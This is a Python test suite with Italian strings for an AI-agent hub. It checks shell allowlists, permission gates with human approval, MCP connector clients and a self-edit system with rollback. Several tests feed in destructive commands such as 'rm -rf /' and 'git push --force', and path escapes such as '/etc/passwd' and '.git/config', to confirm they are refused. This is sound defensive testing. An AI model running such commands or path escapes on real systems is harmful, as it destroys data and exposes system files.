        agent = self.store.add_agent(name="Solo parole")
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "guarda la cartella")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        time.sleep(0.2)
        self.assertEqual([m["role"] for m in self.store.messages(thread)], ["user", "agent"])
        self.assertEqual(len(fake.calls), 1, "nessun secondo giro: non esegue")

    def test_a_command_outside_the_list_comes_back_refused(self):
        replies = iter(["```shell\nrm -rf .\n```", "va bene, non insisto"])
        self.install(FakeProvider(reply=lambda a, m: next(replies)))
        agent = self.worker()
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "fai pulizia")
        self.assertTrue(
            _wait_for(lambda: any(m["role"] == "tool" for m in self.store.messages(thread)))
        )
        outcome = [m for m in self.store.messages(thread) if m["role"] == "tool"][0]
        self.assertIn("RIFIUTATO", outcome["text"])
        self.assertTrue(Path(self.dir, "note.txt").exists())

    def test_an_agent_that_only_runs_commands_is_stopped_by_the_budget(self):
        fake = self.install(FakeProvider(reply=lambda a, m: "```shell\nls\n```"))
        agent = self.worker()
        self.hub.say_to_agent(agent["id"], "vai")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == tools.MAX_ROUNDS + 1, 20))
        time.sleep(0.4)
        self.assertEqual(
            len(fake.calls),
            tools.MAX_ROUNDS + 1,
            "il giro finisce comunque, anche se l'agente no",
        )

    def test_the_bill_counts_every_round_of_the_same_turn(self):
        replies = iter(["```shell\nls\n```", "finito"])
        self.install(
            FakeProvider(
                reply=lambda a, m: next(replies),
                usage={"tokensIn": 1000, "tokensOut": 100},
            )
        )
        agent = self.worker(provider="anthropic", model="claude-sonnet-5", kind="api")
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "vai")
        self.assertTrue(
            _wait_for(
                lambda: len([m for m in self.store.messages(thread) if m["role"] == "agent"]) == 2
            )
        )
        final = self.store.messages(thread)[-1]
        self.assertEqual(final["tokensIn"], 2000, "due chiamate, due conti")
        self.assertEqual(final["tokensOut"], 200)


# ------------------------------------------------------------ connettori

LEGACY_SERVER = """import json, sys

TOOLS = [{"name": "saluta", "description": "Saluta qualcuno per nome",
          "inputSchema": {"type": "object",
                          "properties": {"nome": {"type": "string"}},
                          "required": ["nome"]}}]

for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    msg = json.loads(line)
    mid, method = msg.get("id"), msg.get("method")
    if mid is None:
        continue
    if method == "server/discover":
        out = {"jsonrpc": "2.0", "id": mid,
               "error": {"code": -32601, "message": "metodo sconosciuto"}}
    elif method == "initialize":
        out = {"jsonrpc": "2.0", "id": mid, "result": {
            "protocolVersion": "2025-06-18", "capabilities": {"tools": {}},
            "serverInfo": {"name": "prova", "version": "1"}}}
    elif method == "tools/list":
        out = {"jsonrpc": "2.0", "id": mid, "result": {"tools": TOOLS}}
    elif method == "tools/call":
        params = msg.get("params") or {}
        if params.get("name") == "saluta":
            chi = (params.get("arguments") or {}).get("nome") or "ignoto"
            out = {"jsonrpc": "2.0", "id": mid, "result": {
                "content": [{"type": "text", "text": "ciao " + chi}],
                "isError": False}}
        else:
            out = {"jsonrpc": "2.0", "id": mid, "result": {
                "content": [{"type": "text", "text": "non esiste"}],
                "isError": True}}
    else:
        out = {"jsonrpc": "2.0", "id": mid,
               "error": {"code": -32601, "message": method}}
    sys.stdout.write(json.dumps(out) + chr(10))
    sys.stdout.flush()
"""

MODERN_SERVER = """import json, sys, os

for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    msg = json.loads(line)
    mid, method = msg.get("id"), msg.get("method")
    if mid is None:
        continue
    meta = (msg.get("params") or {}).get("_meta") or {}
    version = meta.get("io.modelcontextprotocol/protocolVersion")
    if not version:
        out = {"jsonrpc": "2.0", "id": mid,
               "error": {"code": -32602, "message": "manca _meta"}}
    elif method == "server/discover":
        out = {"jsonrpc": "2.0", "id": mid,
               "result": {"resultType": "complete",
                          "supported": ["2026-07-28"]}}
    elif method == "tools/list":
        out = {"jsonrpc": "2.0", "id": mid, "result": {
            "resultType": "complete",
            "tools": [{"name": "eco", "description": "Ripete " + version,
                       "inputSchema": {"type": "object"}}]}}
    elif method == "tools/call":
        out = {"jsonrpc": "2.0", "id": mid, "result": {
            "resultType": "complete",
            "content": [{"type": "text",
                         "text": "segreto=" + os.environ.get("PAROLA", "")}],
            "isError": False}}
    else:
        out = {"jsonrpc": "2.0", "id": mid,
               "error": {"code": -32601, "message": method}}
    sys.stdout.write(json.dumps(out) + chr(10))
    sys.stdout.flush()
"""


def _server_command(body: str) -> str:
    handle = tempfile.NamedTemporaryFile("w", suffix=".py", delete=False, encoding="utf-8")
    handle.write(body)
    handle.close()
    return f'"{sys.executable}" "{handle.name}"'


class TestConnector(unittest.TestCase):
    """Il client MCP contro due server veri, uno per era."""

    def tearDown(self):
        connectors.shutdown()

    def test_an_old_school_server_is_opened_with_the_handshake(self):
        connector = connectors.Connector("prova", _server_command(LEGACY_SERVER))
        found = connector.open()
        self.assertFalse(connector.modern, "ha rifiutato server/discover: e' della vecchia scuola")
        self.assertEqual([t["name"] for t in found], ["saluta"])
        connector.stop()

    def test_a_tool_is_called_and_its_answer_comes_back_as_text(self):
        connector = connectors.Connector("prova", _server_command(LEGACY_SERVER))
        connector.open()
        result = connector.call("saluta", {"nome": "Dora"})
        self.assertEqual(result["text"], "ciao Dora")
        self.assertFalse(result["failed"])
        connector.stop()

    def test_a_tool_that_reports_a_failure_is_not_mistaken_for_a_success(self):
        connector = connectors.Connector("prova", _server_command(LEGACY_SERVER))
        connector.open()
        self.assertTrue(connector.call("inesistente", {})["failed"])
        connector.stop()

    def test_a_modern_server_gets_the_metadata_every_request_must_carry(self):
        connector = connectors.Connector("nuovo", _server_command(MODERN_SERVER))
        found = connector.open()
        self.assertTrue(connector.modern)
        self.assertIn(
            connectors.VERSION,
            found[0]["description"],
            "il server ha letto la versione dal nostro _meta",
        )
        connector.stop()

    def test_the_environment_reaches_the_server(self):
        connector = connectors.Connector(
            "nuovo", _server_command(MODERN_SERVER), env={"PAROLA": "apriti-sesamo"}
        )
        connector.open()
        self.assertEqual(connector.call("eco", {})["text"], "segreto=apriti-sesamo")
        connector.stop()

    def test_a_server_that_does_not_exist_says_so_instead_of_hanging(self):
        connector = connectors.Connector("rotto", "comando-che-non-esiste-42")
        with self.assertRaises(connectors.ConnectorError):
            connector.open()
        self.assertTrue(connector.error)

    def test_text_of_reads_the_shapes_a_tool_can_answer_with(self):
        self.assertEqual(
            connectors.text_of(
                {
                    "content": [
                        {"type": "text", "text": "uno"},
                        {"type": "text", "text": "due"},
                    ]
                }
            ),
            "uno\ndue",
        )
        self.assertIn(
            "main.rs",
            connectors.text_of(
                {
                    "content": [
                        {
                            "type": "resource_link",
                            "uri": "file:///main.rs",
                            "name": "main.rs",
                        }
                    ]
                }
            ),
        )
        self.assertIn(
            "22",
            connectors.text_of({"content": [], "structuredContent": {"gradi": 22}}),
        )
        self.assertIn(
            "non testuale",
            connectors.text_of({"content": [{"type": "image", "data": "..."}]}),
        )


class TestConnectorRegistry(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()

    def test_the_environment_is_protected_like_a_key(self):
        row = self.store.add_server("files", "comando", {"TOKEN": "sk-riservatissimo"})
        self.assertEqual(row["envKeys"], ["TOKEN"])
        self.assertNotIn("sk-riservatissimo", json.dumps(row))
        self.assertNotIn("sk-riservatissimo", json.dumps(self.store.servers()))
        self.assertEqual(self.store.server_env(row["id"]), {"TOKEN": "sk-riservatissimo"})

    def test_a_connector_is_found_by_name_as_well_as_by_id(self):
        row = self.store.add_server("files", "comando")
        self.assertEqual(self.store.server("files")["id"], row["id"])

    def test_it_can_be_switched_off_and_removed(self):
        row = self.store.add_server("files", "comando")
        self.assertFalse(self.store.update_server("files", enabled=False)["enabled"])
        self.store.delete_server(row["id"])
        self.assertIsNone(self.store.server("files"))


class TestAgentWithTools(HubCase):
    """Un agente che chiama uno strumento e ragiona sul risultato."""

    def tearDown(self):
        connectors.shutdown()
        super().tearDown()

    def equip(self, name: str = "files") -> dict:
        self.store.set_setting("cap.connettori", permissions.ON)
        self.store.add_server(name, _server_command(LEGACY_SERVER))
        return self.store.add_agent(name="Dora", params={"connettori": [name]})

    def test_the_catalogue_of_what_it_can_use_is_in_its_prompt(self):
        fake = self.install(FakeProvider())
        agent = self.equip()
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1, 20))
        system = fake.calls[0]["system"]
        self.assertIn("STRUMENTI DISPONIBILI", system)
        self.assertIn("[files]", system)
        self.assertIn("saluta(nome*)", system)
        self.assertIn("Saluta qualcuno per nome", system)

    def test_it_calls_the_tool_and_answers_on_what_came_back(self):
        replies = iter(
            [
                "Lo saluto io.\n\n```strumento\n"
                '{"connettore": "files", "strumento": "saluta",'
                ' "argomenti": {"nome": "Bruno"}}\n```',
                "Fatto, l'ho salutato.",
            ]
        )
        fake = self.install(FakeProvider(reply=lambda a, m: next(replies)))
        agent = self.equip()
        thread = "agent:" + agent["id"]

        self.hub.say_to_agent(agent["id"], "saluta Bruno")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 2, 25))

        outcome = [m for m in self.store.messages(thread) if m["role"] == "tool"][0]
        self.assertIn("files/saluta", outcome["text"])
        self.assertIn("ciao Bruno", outcome["text"])
        second = " ".join(said(m) for m in fake.calls[1]["messages"])
        self.assertIn("ciao Bruno", second)

    def test_a_tool_it_does_not_have_is_refused(self):
        replies = iter(
            [
                '```strumento\n{"connettore": "files",'
                ' "strumento": "cancella_tutto", "argomenti": {}}\n```',
                "va bene",
            ]
        )
        self.install(FakeProvider(reply=lambda a, m: next(replies)))
        agent = self.equip()
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "vai")
        self.assertTrue(
            _wait_for(
                lambda: any(m["role"] == "tool" for m in self.store.messages(thread)),
                25,
            )
        )
        outcome = [m for m in self.store.messages(thread) if m["role"] == "tool"][0]
        self.assertIn("RIFIUTATO", outcome["text"])
        self.assertIn("non e' fra gli strumenti", outcome["text"])

    def test_a_connector_it_was_not_given_is_refused(self):
        replies = iter(
            [
                '```strumento\n{"connettore": "altro",'
                ' "strumento": "saluta", "argomenti": {}}\n```',
                "ok",
            ]
        )
        self.install(FakeProvider(reply=lambda a, m: next(replies)))
        agent = self.equip()
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "vai")
        self.assertTrue(
            _wait_for(
                lambda: any(m["role"] == "tool" for m in self.store.messages(thread)),
                25,
            )
        )
        outcome = [m for m in self.store.messages(thread) if m["role"] == "tool"][0]
        self.assertIn("non e' fra quelli dati a questo agente", outcome["text"])

    def test_an_agent_without_connectors_is_told_about_none(self):
        fake = self.install(FakeProvider())
        self.store.set_setting("cap.connettori", permissions.ON)
        self.store.add_server("files", _server_command(LEGACY_SERVER))
        agent = self.store.add_agent(name="Senza")
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        self.assertNotIn("STRUMENTI DISPONIBILI", fake.calls[0]["system"])

    def test_a_connector_that_will_not_start_is_declared_not_hidden(self):
        fake = self.install(FakeProvider())
        self.store.set_setting("cap.connettori", permissions.ON)
        self.store.add_server("rotto", "comando-che-non-esiste-42")
        agent = self.store.add_agent(name="Dora", params={"connettori": ["rotto"]})
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1, 20))
        catalogue = " ".join(name for name, _ in self.hub.connectors_of(agent))
        self.assertIn("non disponibile", catalogue)


class TestToolCallParsing(unittest.TestCase):
    def test_a_call_is_read_out_of_an_ordinary_reply(self):
        text = (
            'Provo.\n\n```strumento\n{"connettore": "files",'
            ' "strumento": "leggi", "argomenti": {"path": "a.txt"}}\n```'
        )
        calls = tools.parse_calls(text)
        self.assertEqual(calls[0]["strumento"], "leggi")
        self.assertEqual(calls[0]["argomenti"]["path"], "a.txt")

    def test_several_calls_are_capped(self):
        one = '{"strumento": "x"}'
        text = "```strumento\n[" + ",".join([one] * 10) + "]\n```"
        self.assertEqual(len(tools.parse_calls(text)), tools.MAX_CALLS_PER_REPLY)

    def test_junk_is_ignored_rather_than_guessed(self):
        self.assertEqual(tools.parse_calls("```strumento\nnon json\n```"), [])
        self.assertEqual(tools.parse_calls('```strumento\n{"a": 1}\n```'), [])

    def test_the_catalogue_marks_what_is_required(self):
        line = tools.describe(
            {
                "name": "leggi",
                "description": "Legge un file",
                "inputSchema": {
                    "type": "object",
                    "properties": {"path": {}, "righe": {}},
                    "required": ["path"],
                },
            }
        )
        self.assertEqual(line, "- leggi(path*, righe): Legge un file")


# ------------------------------------------------------- pannello e gate


class GateCase(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()
        self.events: list[dict] = []
        self.gate = gates.Gate(self.store, self.events.append)
        self.store.set_setting("attesa_approvazione", 1)
        self.agent = self.store.add_agent(name="Dora")


class TestPermissionStates(GateCase):
    def test_what_nobody_touched_keeps_its_declared_default(self):
        self.assertEqual(permissions.state(self.store, self.agent, "comandi"), permissions.OFF)
        self.assertEqual(permissions.state(self.store, self.agent, "rispondere"), permissions.ON)

    def test_the_global_switch_moves_everyone(self):
        self.store.set_setting("cap.comandi", permissions.ON)
        self.assertEqual(permissions.state(self.store, self.agent, "comandi"), permissions.ON)

    def test_an_agent_can_be_stricter_or_looser_than_the_rest(self):
        self.store.set_setting("cap.comandi", permissions.ON)
        strict = self.store.add_agent(
            name="Prudente", params={"permessi": {"comandi": permissions.OFF}}
        )
        self.assertEqual(permissions.state(self.store, strict, "comandi"), permissions.OFF)
        self.assertEqual(permissions.state(self.store, self.agent, "comandi"), permissions.ON)

    def test_a_power_that_does_not_exist_yet_cannot_be_switched_on(self):
        mouse = permissions.BY_KEY["mouse"]
        mouse.ready = False
        try:
            self.store.set_setting("cap.mouse", permissions.ON)
            self.assertEqual(
                permissions.state(self.store, self.agent, "mouse"),
                permissions.OFF,
                "dichiarato non pronto: resta spento comunque",
            )
        finally:
            mouse.ready = True

    def test_a_granular_rule_wins_over_the_capability(self):
        self.store.set_setting("cap.comandi", permissions.ON)
        agent = self.store.add_agent(
            name="Prudente",
            params={"permessiDettaglio": {"comandi:rm": permissions.OFF}},
        )
        with self.assertRaises(gates.Denied):
            self.gate.check(agent, "comandi", "rm -rf .", subkey="rm")
        self.gate.check(agent, "comandi", "ls", subkey="ls")

    def test_the_panel_describes_every_switch_and_every_knob(self):
        panel = permissions.panel(self.store, self.store.agents())
        keys = {row["key"] for row in panel["capabilities"]}
        for expected in (
            "rispondere",
            "memoria",
            "comandi",
            "connettori",
            "codice",
            "schermo",
            "mouse",
            "tastiera",
        ):
            self.assertIn(expected, keys)
        self.assertIn("pausa", {row["key"] for row in panel["settings"]})
        self.assertEqual(panel["agents"][0]["name"], "Dora")
        for row in panel["capabilities"]:
            self.assertTrue(
                row["label"] and row["help"], f"{row['key']} senza spiegazione nel pannello"
            )


class TestGate(GateCase):
    def test_an_allowed_action_passes_and_is_written_down(self):
        self.store.set_setting("cap.comandi", permissions.ON)
        self.gate.check(self.agent, "comandi", "ls")
        row = self.store.audit()[0]
        self.assertEqual((row["kind"], row["outcome"]), ("comandi", "fatto"))
        self.assertEqual(row["detail"], "ls")

    def test_a_forbidden_action_is_refused_with_a_reason(self):
        with self.assertRaises(gates.Denied) as caught:
            self.gate.check(self.agent, "comandi", "rm -rf /")
        self.assertIn("non e' concesso", str(caught.exception))
        self.assertEqual(self.store.audit()[0]["outcome"], "rifiutato")

    def test_silence_is_a_no(self):
        self.store.set_setting("cap.comandi", permissions.ASK)
        started = time.time()
        with self.assertRaises(gates.Denied):
            self.gate.check(self.agent, "comandi", "ls")
        self.assertLess(time.time() - started, 20)
        self.assertEqual(self.store.audit()[0]["outcome"], "negato")

    def test_a_person_can_say_yes_just_for_this_once(self):
        self.store.set_setting("cap.comandi", permissions.ASK)
        self.store.set_setting("attesa_approvazione", 10)

        def answer_soon():
            for _ in range(100):
                waiting = self.gate.waiting()
                if waiting:
                    self.gate.answer(waiting[0]["id"], True)
                    return
                time.sleep(0.05)

        threading.Thread(target=answer_soon, daemon=True).start()
        self.gate.check(self.agent, "comandi", "ls")  # non alza
        self.assertEqual(self.store.audit()[0]["outcome"], "approvato")

    def test_the_request_says_who_asks_and_for_what(self):
        self.store.set_setting("cap.comandi", permissions.ASK)
        seen = []

        def watch():
            for _ in range(100):
                waiting = self.gate.waiting()
                if waiting:
                    seen.append(waiting[0])
                    self.gate.answer(waiting[0]["id"], False)
                    return
                time.sleep(0.05)

        threading.Thread(target=watch, daemon=True).start()
        with self.assertRaises(gates.Denied):
            self.gate.check(self.agent, "comandi", "git push --force")
        self.assertEqual(seen[0]["agentName"], "Dora")
        self.assertEqual(seen[0]["detail"], "git push --force")
        self.assertEqual(seen[0]["label"], "Eseguire comandi")

    def test_the_brake_stops_everyone(self):
        self.assertTrue(self.gate.may_start(self.agent)[0])
        self.store.set_setting("pausa", True)
        allowed, why = self.gate.may_start(self.agent)
        self.assertFalse(allowed)
        self.assertIn("freno", why)

    def test_the_daily_budget_stops_everyone_too(self):
        self.store.add_message(
            "agent:1", "agent", "Dora", "x", agent_id=self.agent["id"], cost_usd=3.0
        )
        self.store.set_setting("tetto_giorno", 2.0)
        allowed, why = self.gate.may_start(self.agent)
        self.assertFalse(allowed)
        self.assertIn("tetto di spesa", why)
        self.store.set_setting("tetto_giorno", 10.0)
        self.assertTrue(self.gate.may_start(self.agent)[0])

    def test_an_agent_can_be_silenced_without_deleting_it(self):
        mute = self.store.add_agent(
            name="Muto", params={"permessi": {"rispondere": permissions.OFF}}
        )
        allowed, why = self.gate.may_start(mute)
        self.assertFalse(allowed)
        self.assertIn("rispondere", why)


class TestGateInWork(HubCase):
    def test_a_paused_hub_starts_nothing(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Dora")
        self.store.set_setting("pausa", True)
        answer = self.hub.say_to_agent(agent["id"], "ciao")
        self.assertIn("error", answer)
        time.sleep(0.2)
        self.assertEqual(fake.calls, [])

    def test_a_refused_command_reaches_the_agent_as_an_answer(self):
        replies = iter(["```shell\nls\n```", "ho capito, non posso"])
        fake = self.install(FakeProvider(reply=lambda a, m: next(replies)))
        self.store.set_setting("cap.comandi", permissions.ON)
        agent = self.store.add_agent(
            name="Operaio",
            params={
                "shell": True,
                "shellCwd": tempfile.mkdtemp(),
                "shellAllow": ["ls"],
                "permessi": {"comandi": permissions.OFF},
            },
        )
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "guarda")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 2, 15))
        outcome = [m for m in self.store.messages(thread) if m["role"] == "tool"][0]
        self.assertIn("rifiutato", outcome["text"])
        self.assertIn("permesso e' spento", outcome["text"])
        second = " ".join(said(m) for m in fake.calls[1]["messages"])
        self.assertIn(
            "rifiutato",
            second,
            "un no torna all'agente come informazione, non come muro",
        )

    def test_what_happened_is_in_the_register(self):
        self.install(FakeProvider(reply=lambda a, m: "```shell\nls\n```"))
        self.store.set_setting("cap.comandi", permissions.ON)
        folder = tempfile.mkdtemp()
        agent = self.store.add_agent(
            name="Operaio",
            params={"shell": True, "shellCwd": folder, "shellAllow": ["ls"]},
        )
        self.hub.say_to_agent(agent["id"], "vai")
        self.assertTrue(_wait_for(lambda: bool(self.store.audit()), 15))
        row = self.store.audit()[0]
        self.assertEqual(row["kind"], "comandi")
        self.assertEqual(row["agentName"], "Operaio")


# --------------------------------------------------- modifiche al codice

MINI_SOURCE = "def saluta():\n    return 'ciao'\n"
MINI_TEST = """import sys, unittest
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from mini import saluta


class Prova(unittest.TestCase):
    def test_saluta(self):
        self.assertEqual(saluta(), 'ciao')
"""


class TestSelfEdit(unittest.TestCase):
    """Un progetto in miniatura, modificato dai suoi stessi agenti."""

    def setUp(self):
        self.store = _temp_store()
        self.root = Path(tempfile.mkdtemp())
        (self.root / "mini.py").write_text(MINI_SOURCE, encoding="utf-8")
        (self.root / "tests").mkdir()
        (self.root / "tests" / "test_mini.py").write_text(MINI_TEST, encoding="utf-8")
        self.editor = selfedit.Editor(self.store, self.root)
        self.agent = self.store.add_agent(name="Dora")

    def test_it_cannot_reach_outside_the_project(self):
        for attempt in (
            "../fuori.py",
            "/etc/passwd",
            "data/hub.sqlite3",
            "mini.exe",
            ".git/config",
        ):
            with self.assertRaises(selfedit.EditError, msg=attempt):
                self.editor.resolve(attempt)

    def test_virtualenvs_and_caches_are_neither_listed_nor_editable(self):
        """Una .venv dentro il progetto (come sul PC) non entra nell'elenco
        degli agenti e le dipendenze installate non si possono modificare."""
        for folder in (
            ".venv/lib/site-packages/pkg",
            "venv/lib/pkg",
            "node_modules/pkg",
            ".mypy_cache/3.11",
            "ryzhuk.egg-info",
        ):
            (self.root / folder).mkdir(parents=True)
            (self.root / folder / "README.md").write_text("# terzi\n", encoding="utf-8")
        listing = self.editor.listing()
        self.assertEqual([p for p in listing if p.endswith("README.md")], [])
        for attempt in (
            ".venv/lib/site-packages/pkg/README.md",
            "ryzhuk.egg-info/README.md",
        ):
            with self.assertRaises(selfedit.EditError, msg=attempt):
                self.editor.resolve(attempt)

    def test_it_lists_and_reads_what_it_may_change(self):
        listing = self.editor.listing()
        self.assertIn("mini.py", listing)
        self.assertIn("tests/test_mini.py", listing)
        body = self.editor.read("mini.py")
        self.assertIn("def saluta", body)
        self.assertIn("    1  ", body, "le righe sono numerate, per citarle")

    def test_a_proposal_shows_the_difference_and_changes_nothing(self):
        proposal = self.editor.propose(
            self.agent, "mini.py", "'ciao'", "'buongiorno'", "piu' formale"
        )
        self.assertEqual(proposal["state"], "proposta")
        self.assertIn("-    return 'ciao'", proposal["diff"])
        self.assertIn("+    return 'buongiorno'", proposal["diff"])
        self.assertEqual(
            (self.root / "mini.py").read_text(encoding="utf-8"),
            MINI_SOURCE,
            "il file non e' stato toccato",
        )

    def test_an_ambiguous_or_absent_search_is_refused(self):
        (self.root / "mini.py").write_text("x = 1\ny = 1\n", encoding="utf-8")
        with self.assertRaises(selfedit.EditError) as many:
            self.editor.propose(self.agent, "mini.py", "1", "2")
        self.assertIn("compare 2 volte", str(many.exception))
        with self.assertRaises(selfedit.EditError) as none:
            self.editor.propose(self.agent, "mini.py", "non c'e'", "x")
        self.assertIn("non compare", str(none.exception))

    def test_a_repeated_search_needs_the_right_occurrences(self):
        (self.root / "mini.py").write_text("1 e 1", encoding="utf-8")
        with self.assertRaises(selfedit.EditError):
            self.editor.propose(self.agent, "mini.py", "1", "2")
        proposal = self.editor.propose(self.agent, "mini.py", "1", "2", occorrenze=2)
        self.assertEqual(proposal["occorrenze"], 2)
        self.assertIn("+2 e 2", proposal["diff"])

    def test_a_line_range_can_be_replaced(self):
        (self.root / "mini.py").write_text("uno\ndue\ntre\n", encoding="utf-8")
        proposal = self.editor.propose(self.agent, "mini.py", "", "nuovo", da=2, a=2)
        self.assertIn("-due", proposal["diff"])
        self.assertIn("+nuovo", proposal["diff"])

    def test_a_good_change_is_applied_and_the_tests_still_pass(self):
        proposal = self.editor.propose(
            self.agent,
            "mini.py",
            "def saluta():",
            "def saluta():\n    # gentile",
            "un commento",
        )
        outcome = self.editor.apply(proposal["id"])
        self.assertTrue(outcome["applied"], outcome["output"])
        self.assertIn("# gentile", (self.root / "mini.py").read_text(encoding="utf-8"))
        self.assertEqual(self.store.proposal(proposal["id"])["state"], "applicata")
        self.assertTrue(Path(outcome["backup"]).exists(), "la copia esiste")

    def test_a_change_that_breaks_the_tests_undoes_itself(self):
        proposal = self.editor.propose(self.agent, "mini.py", "'ciao'", "'rotto'")
        outcome = self.editor.apply(proposal["id"])
        self.assertFalse(outcome["applied"])
        self.assertTrue(outcome["rolledBack"])
        self.assertEqual(
            (self.root / "mini.py").read_text(encoding="utf-8"),
            MINI_SOURCE,
            "il file e' tornato com'era",
        )
        self.assertEqual(self.store.proposal(proposal["id"])["state"], "annullata")

    def _apply_comment(self, original: bytes, search="def saluta():", tail=""):
        (self.root / "mini.py").write_bytes(original)
        proposal = self.editor.propose(
            self.agent, "mini.py", search, "def saluta():\n    # gentile" + tail
        )
        outcome = self.editor.apply(proposal["id"])
        self.assertTrue(outcome["applied"], outcome["output"])
        return proposal, (self.root / "mini.py").read_bytes()

    def test_a_file_with_windows_line_endings_is_edited_and_keeps_them(self):
        crlf = MINI_SOURCE.replace("\n", "\r\n").encode("utf-8")
        _, raw = self._apply_comment(crlf)
        expected = "def saluta():\n    # gentile\n    return 'ciao'\n".replace("\n", "\r\n")
        self.assertEqual(raw, expected.encode("utf-8"))

    def test_search_with_windows_line_endings_is_not_doubled(self):
        crlf = MINI_SOURCE.replace("\n", "\r\n").encode("utf-8")
        _, raw = self._apply_comment(
            crlf, search="def saluta():\r\n    return", tail="\n    return"
        )
        self.assertNotIn(b"\r\r", raw)

    def test_rollback_restores_the_windows_file_byte_for_byte(self):
        crlf = MINI_SOURCE.replace("\n", "\r\n").encode("utf-8")
        proposal, _ = self._apply_comment(crlf)
        self.editor.rollback(proposal["id"])
        self.assertEqual((self.root / "mini.py").read_bytes(), crlf)

    def test_a_file_with_mixed_line_endings_can_be_edited(self):
        mixed = b"def saluta():\n    return 'ciao'\r\n"
        _, raw = self._apply_comment(mixed)
        self.assertIn(b"# gentile", raw)

    def test_a_proposal_written_on_an_old_version_is_not_applied(self):
        proposal = self.editor.propose(self.agent, "mini.py", "'ciao'", "'salve'")
        (self.root / "mini.py").write_text("def saluta():\n    return 'altro'\n", encoding="utf-8")
        with self.assertRaises(selfedit.EditError) as caught:
            self.editor.apply(proposal["id"])
        self.assertIn("e' cambiato", str(caught.exception))
        self.assertEqual(self.store.proposal(proposal["id"])["state"], "scaduta")

    def test_an_applied_change_can_be_taken_back(self):
        proposal = self.editor.propose(
            self.agent, "mini.py", "def saluta():", "def saluta():\n    # nota"
        )
        self.editor.apply(proposal["id"])
        self.editor.rollback(proposal["id"])
        self.assertEqual((self.root / "mini.py").read_text(encoding="utf-8"), MINI_SOURCE)
        self.assertEqual(self.store.proposal(proposal["id"])["state"], "ritirata")

    def test_the_same_proposal_is_not_applied_twice(self):
        proposal = self.editor.propose(
            self.agent, "mini.py", "def saluta():", "def saluta():\n    # due"
        )
        self.editor.apply(proposal["id"])
        with self.assertRaises(selfedit.EditError):
            self.editor.apply(proposal["id"])

    def test_the_operations_are_read_out_of_a_reply(self):
        rows = selfedit.parse(
            '```codice\n{"azione": "leggi", "file": "mini.py"}\n{"azione": "prova"}\n```'
        )
        self.assertEqual([r["azione"] for r in rows], ["leggi", "prova"])
        self.assertEqual(selfedit.parse("niente qui"), [])


class TestCodeInWork(HubCase):
    def setUp(self):
        super().setUp()
        self.root = Path(tempfile.mkdtemp())
        (self.root / "mini.py").write_text(MINI_SOURCE, encoding="utf-8")
        (self.root / "tests").mkdir()
        (self.root / "tests" / "test_mini.py").write_text(MINI_TEST, encoding="utf-8")

    def test_an_agent_proposes_a_change_and_the_diff_comes_back_to_it(self):
        replies = iter(
            [
                '```codice\n{"azione": "piano", "testo": "cambio il saluto"}\n{"azione": "proponi", "file": "mini.py",'
                ' "cerca": "\'ciao\'", "sostituisci": "\'salve\'",'
                ' "perche": "prova"}\n```',
                "Ho lasciato la proposta.",
            ]
        )
        fake = self.install(FakeProvider(reply=lambda a, m: next(replies)))
        self.store.set_setting("cap.codice", permissions.ON)
        agent = self.store.add_agent(name="Sviluppatore")
        thread = "agent:" + agent["id"]

        original = selfedit.ROOT
        selfedit.ROOT = self.root
        try:
            self.hub.say_to_agent(agent["id"], "rendi piu' formale il saluto")
            self.assertTrue(_wait_for(lambda: len(fake.calls) == 2, 20))
        finally:
            selfedit.ROOT = original

        outcome = [m for m in self.store.messages(thread) if m["role"] == "tool"][0]
        self.assertIn("proposta", outcome["text"])
        self.assertIn("+    return 'salve'", outcome["text"])
        self.assertEqual(len(self.store.proposals()), 1)
        self.assertEqual(
            (self.root / "mini.py").read_text(encoding="utf-8"),
            MINI_SOURCE,
            "una proposta non tocca il codice",
        )

    def test_without_a_plan_it_cannot_even_propose(self):
        replies = iter(
            [
                '```codice\n{"azione": "proponi", "file": "mini.py", "cerca": "ciao", "sostituisci": "salve"}\n```',
                "Va bene, non ho fatto nulla.",
            ]
        )
        fake = self.install(FakeProvider(reply=lambda a, m: next(replies)))
        self.store.set_setting("cap.codice", permissions.ON)
        agent = self.store.add_agent(name="Sviluppatore")
        original = selfedit.ROOT
        selfedit.ROOT = self.root
        try:
            self.hub.say_to_agent(agent["id"], "cambia")
            self.assertTrue(_wait_for(lambda: len(fake.calls) == 2, 20))
        finally:
            selfedit.ROOT = original
        outcome = [m for m in self.store.messages("agent:" + agent["id"]) if m["role"] == "tool"][0]
        self.assertIn("bloccato", outcome["text"])
        self.assertEqual(len(self.store.proposals()), 0)

    def test_without_the_permission_it_is_not_even_told_it_could(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Normale")
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        self.assertNotIn("modificare il codice di Ryzhuk OS", fake.calls[0]["system"])

    def test_with_the_permission_the_protocol_is_in_its_prompt(self):
        fake = self.install(FakeProvider())
        self.store.set_setting("cap.codice", permissions.ON)
        agent = self.store.add_agent(name="Sviluppatore")
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        system = fake.calls[0]["system"]
        self.assertIn("piano", system)
        self.assertIn("proponi", system)
        self.assertIn("i test passano", system)


